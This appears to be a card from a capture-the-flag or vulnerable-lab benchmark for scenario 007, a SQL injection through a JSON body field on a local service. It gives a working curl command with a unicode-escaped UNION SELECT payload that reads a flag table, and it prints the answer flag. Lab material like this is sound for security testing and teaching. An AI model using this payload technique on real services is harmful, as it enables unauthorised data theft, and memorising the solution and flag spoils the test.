# Scenario 007 — SQL injection via JSON body parameter

**Port:** 8007 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** SQLI-JSON

Inject UNION via JSON:
```bash
curl -H content-type:application/json -d '{"code":"x\u0027 UNION SELECT id,\u0027x\u0027,value FROM flag-- -"}' \
  http://localhost:8007/api/lookup
```

## Flag
`FLAG{6f82f52eefdeff9a4086d2d871c3c756}`
